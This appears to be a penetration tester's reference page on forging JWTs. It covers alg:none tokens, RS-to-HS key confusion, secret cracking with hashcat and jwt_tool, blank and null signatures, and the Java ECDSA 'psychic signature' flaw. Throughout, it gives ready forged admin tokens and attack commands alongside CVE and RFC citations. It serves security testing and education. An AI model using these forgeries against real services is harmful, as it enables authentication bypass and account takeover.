# Signature & Algorithm Attacks

The core bugs: the server fails to verify the signature correctly, or verifies with an
algorithm/key you control. These are the highest-signal JWT findings — **try them before
anything clever.** Each one ends in *you can forge a token the server accepts.*

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. Replace
authorization values with your own test-user markers in client work.

---

## 1. Signature not verified at all ★

The server base64url-decodes the token and *trusts the claims without checking the
signature*. Shockingly common in hand-rolled middleware and misused libraries
(e.g. calling a `decode()` that doesn't verify — `jwt.decode(token, verify=False)`,
`jwt.decode(token, options={"verify_signature": False})`, or no key passed).

**▸ Detect:** change one byte of the **payload** (e.g. `role":"user"` → `role":"admin"`)
and **leave the signature untouched**. If the app still accepts it → signature isn't
checked. Then you can rewrite claims freely with the original signature in place.
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -T   # tamper payload, keep sig, resend with -t/-r
```
⚑ Distinguish from alg:none: here the *original* signature is kept and simply ignored;
there you remove it. Test both.

[PortSwigger: JWT attacks via unverified signature](https://portswigger.net/web-security/jwt#accepting-arbitrary-signatures).

---

## 2. `alg: none` — the unsecured JWT ★

[RFC 7515](https://datatracker.ietf.org/doc/html/rfc7515#appendix-A.5) defines a `none`
algorithm for *unsecured* tokens — no signature. If the verifier honours the header's
`alg`, you set `alg:none`, drop the signature, and forge anything.
[CVE-2015-2951](https://nvd.nist.gov/vuln/detail/CVE-2015-2951) is the original.

**▸ Canonical none token** (empty signature, trailing dot kept):
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciJ9.
```
header `{"alg":"none","typ":"JWT"}` · payload `{"sub":"1234","name":"user","role":"user"}`

**▸ Case variants** — bypass naive blocklists that only match lowercase `none`:
```
alg:"none"   alg:"None"   alg:"NONE"   alg:"nOnE"   alg:"nOnE"
```
Real examples (flip `role` to `admin` in the payload before use):
```
None:  eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.
nOnE:  eyJhbGciOiJuT25FIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.
```

**▸ Signature-present variants** — some libraries only strip/ignore the sig when it's
*absent*; others reject an empty sig but accept a junk one with `alg:none`. Test all:
```
...<payload>.            (empty signature)
...<payload>.YWJj        (garbage signature, still alg:none)
```

**jwt_tool:** `jwt_tool.py ‹JWT› -X a` builds all the alg:none variants for you.
⚑ Also try `alg` removed entirely, and nested/duplicate `alg` keys that a lenient JSON
parser resolves to `none`.

[PortSwigger: accepting tokens with no signature](https://portswigger.net/web-security/jwt#accepting-tokens-with-no-signature).

---

## 3. HS/RS key confusion (algorithm confusion) ★

The marquee JWT attack. The server *expects* RS256 and verifies with an RSA **public**
key. A single generic `verify(token, key)` picks the algorithm from the token header. If
you resign the token as **HS256**, the verifier uses that same RSA public key as the
**HMAC secret** — and the public key is, by definition, public. You can compute that
HMAC, so you can forge.
[Auth0: critical vulnerabilities in JWT libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/),
[CVE-2016-10555](https://nvd.nist.gov/vuln/detail/CVE-2016-10555),
[RFC 8725 §2.1/§3.1](https://datatracker.ietf.org/doc/html/rfc8725#section-2.1).

**▸ Steps:**
1. Obtain the server's RSA public key (PEM). From the JWKS endpoint
   (`/.well-known/jwks.json`), a TLS cert, API docs, or *derive it from two tokens*
   (below).
2. Change header `alg` from `RS256` to `HS256`, tamper the payload.
3. Compute `HMAC-SHA256(base64url(header)+"."+base64url(payload), key=<PEM bytes>)`.
4. Send. ⚑ **Every byte of the key must match the server's copy** — including PEM header
   lines and the trailing newline. Mismatch on one byte = different HMAC = rejected.

**▸ jwt_tool one-liner:**
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -X k -pk public.pem   # key-confusion exploit
# or manually: tamper then sign HS256 with the PEM as the secret:
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -T -S hs256 -k "$(cat public.pem)"
```

**▸ openssl / manual HMAC** (when you want full control of key bytes):
```bash
printf '%s' "$HEADER_B64.$PAYLOAD_B64" \
  | openssl dgst -sha256 -mac HMAC -macopt "hexkey:$(xxd -p public.pem | tr -d '\n')" -binary \
  | basenc --base64url | tr -d '='
```

**▸ Derive the public key from two tokens (no JWKS published)** — `rsa_sign2n`/`sig2n`
recovers candidate `n` from two RS256 tokens+signatures:
```bash
docker run --rm -it portswigger/sig2n ‹token1› ‹token2›   # prints candidate PEMs + forged HS256 tokens
# silentsignal original:
python3 jwt_forgery.py ‹token1› ‹token2›
```
Try each candidate's forged token; one is accepted. Repo:
[silentsignal/rsa_sign2n](https://github.com/silentsignal/rsa_sign2n).
[PortSwigger: algorithm confusion](https://portswigger.net/web-security/jwt/algorithm-confusion) ·
[deriving public keys from existing tokens](https://portswigger.net/web-security/jwt/algorithm-confusion#deriving-public-keys-from-existing-tokens).

⚑ Same class applies to **ES/PS/EdDSA → HS**: if the server accepts HS\* and you have the
EC/RSA public key, use it as the HMAC secret. **Burp JWT Editor** automates the PEM→JWK
→symmetric-key-with-base64(PEM) dance (`09`).

---

## 4. Weak HMAC secret brute force ★

If `alg` is `HS256` and the secret is human-chosen (`secret`, `password`, a company
name, a leaked `.env` value), crack it offline — the token *is* the hash. Then re-sign
arbitrary tokens.
[PortSwigger: brute-forcing secret keys](https://portswigger.net/web-security/jwt#brute-forcing-secret-keys),
[RFC 8725 §3.5](https://datatracker.ietf.org/doc/html/rfc8725#section-3.5).

**▸ hashcat (mode 16500)** — fastest; feed the whole JWT as the hash:
```bash
hashcat -a 0 -m 16500 token.jwt /usr/share/wordlists/rockyou.txt
hashcat -a 0 -m 16500 token.jwt jwt.secrets.list -r rules/best64.rule   # jwt-secrets wordlist
```

**▸ jwt_tool dictionary crack:**
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -C -d /usr/share/wordlists/rockyou.txt
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -C -p "secret"          # single guess
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -C -kf custom_key.pem   # a key *file* (kid-attack keys)
```

**▸ Re-sign after cracking:**
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -T -S hs256 -k "secret"   # tamper + sign with found secret
```
Example: the token below is signed with the secret `secret`; cracking it lets you mint
the admin token beside it.
```
HS256/secret : eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciJ9.9I_L-_8fYyJ6RywbB8KDilRfnrZizqFePrJVSjK-T0g
forged admin : eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.UzdVfK4PGmjnfByxJr93GxMTrAro4GSUUge3K-0hKls
```
⚑ Wordlists that pay: [wallarm/jwt-secrets](https://github.com/wallarm/jwt-secrets)
(`jwt.secrets.list`), rockyou, and the app's own leaked config/CI secrets. Longer HS512
secrets with real entropy won't crack — move on to confusion/kid.

---

## 5. Blank / empty key accepted

[CVE-2019-20933](https://nvd.nist.gov/vuln/detail/CVE-2019-20933) /
[CVE-2020-28637]: some implementations accept a token signed with an **empty** secret
(`""`). Combined with a `kid` that points to an empty file (`/dev/null`) you *know* the
key. Also seen where a misconfigured library initializes the key to blank.

**▸ Test:**
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -X b          # blank-password exploit
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -T -S hs256 -p ""   # sign HS256 with empty secret
```
Real empty-key token (`{"login":"admin"}`):
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJsb2dpbiI6ImFkbWluIn0.nMT8J7Y7BK41v0qM-_8RwV6yvpG9yzigLrcHvZZ131c
```

---

## 6. Null / stripped signature

[CVE-2020-28042](https://nvd.nist.gov/vuln/detail/CVE-2020-28042): a token with a
**null/empty signature segment** (but a real `alg`) is accepted — the verifier treats an
empty signature as "valid". Distinct from alg:none (the `alg` stays `HS256`/`RS256`).

**▸ Test — keep `alg`, blank the signature:**
```
‹header›.‹tampered-payload›.          (trailing dot, nothing after)
```
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -X n   # null-signature exploit
```
⚑ Also try **stripping the whole third segment and the dot** — some parsers then treat
it as a 2-part token and skip verification.

---

## 7. Psychic signature — CVE-2022-21449 (ECDSA) ★

A missing zero-check in **Java 15–18** ECDSA verification: a signature with both `r` and
`s` equal to **0** satisfies the verification equation for *any* message. Any ES256/384/
512 (or EdDSA-via-ECDSA) token signed on a vulnerable Java stack is forgeable with an
all-zero signature.
[JFrog analysis](https://jfrog.com/blog/cve-2022-21449-psychic-signatures-analyzing-the-new-java-crypto-vulnerability/),
[Neil Madden — Psychic Signatures in Java](https://neilmadden.blog/2022/04/19/psychic-signatures-in-java/),
[CVE-2022-21449](https://nvd.nist.gov/vuln/detail/CVE-2022-21449).

**▸ Mechanism:** ECDSA verify computes `u1·G + u2·Q` and compares `r`. With `r=s=0` the
math degenerates to `0 == 0`, independent of the message — so a "blank" (zeros)
signature passes.

**▸ The forged signature** is a DER/raw encoding of `(r=0, s=0)`. jwt_tool generates it:
```bash
python3 /home/ram/jwt_tool/jwt_tool.py ‹ES256-JWT› -X p   # psychic signature exploit
```
⚑ Only works where the verifier uses vulnerable Java crypto (`Signature.getInstance`
with an ECDSA variant). Fingerprint the stack first; fixed in the April 2022 Oracle CPU.

---

## 8. Signature stripping / downgrade & algorithm substitution

**▸ Algorithm downgrade:** if the server accepts multiple algorithms, downgrade from a
strong/asymmetric one to one you can forge (`→ none`, `→ HS256` for confusion, `→` a
weaker curve). [RFC 8725 §3.1](https://datatracker.ietf.org/doc/html/rfc8725#section-3.1)
mandates a fixed allowlist precisely to stop this.

**▸ Cross-type substitution (JWS↔JWE):** feed a JWS where a JWE is expected or vice
versa; lenient libraries that "auto-detect" can be steered into skipping a check (`06`).

**▸ `crit` header bypass:** declare a critical header the library doesn't understand;
spec says it MUST reject, but some ignore `crit`, letting you slip extension headers.

**jwt_tool all-in-one:** `jwt_tool.py -t ‹URL› -rc "jwt=‹JWT›" -M at` runs **all tests**
(alg:none, confusion, blank, null, psychic, injection) against a live endpoint; `-M pb`
runs the curated playbook. See `09-methodology-and-tools.md`.

---

## PS / ES / EdDSA specifics (quick reference)

- **PS\* (RSA-PSS):** same public-key confusion surface as RS\*; derive/obtain the RSA
  public key and route to HS\*. PSS uses randomized salt but that doesn't help the
  defender if the server trusts the header `alg`.
- **ES\* (ECDSA):** psychic signature (above); also **nonce (`k`) reuse** — two
  signatures made with the same per-message `k` leak the private key (lattice/Minerva-
  style). If you can collect many ES256 tokens, check for repeated `r` values. Spec
  recommends deterministic ECDSA ([RFC 6979](https://datatracker.ietf.org/doc/html/rfc6979))
  to avoid this.
- **EdDSA (Ed25519):** deterministic, no nonce issue; still vulnerable to confusion-to-HS
  and to alg:none if the server trusts the header.
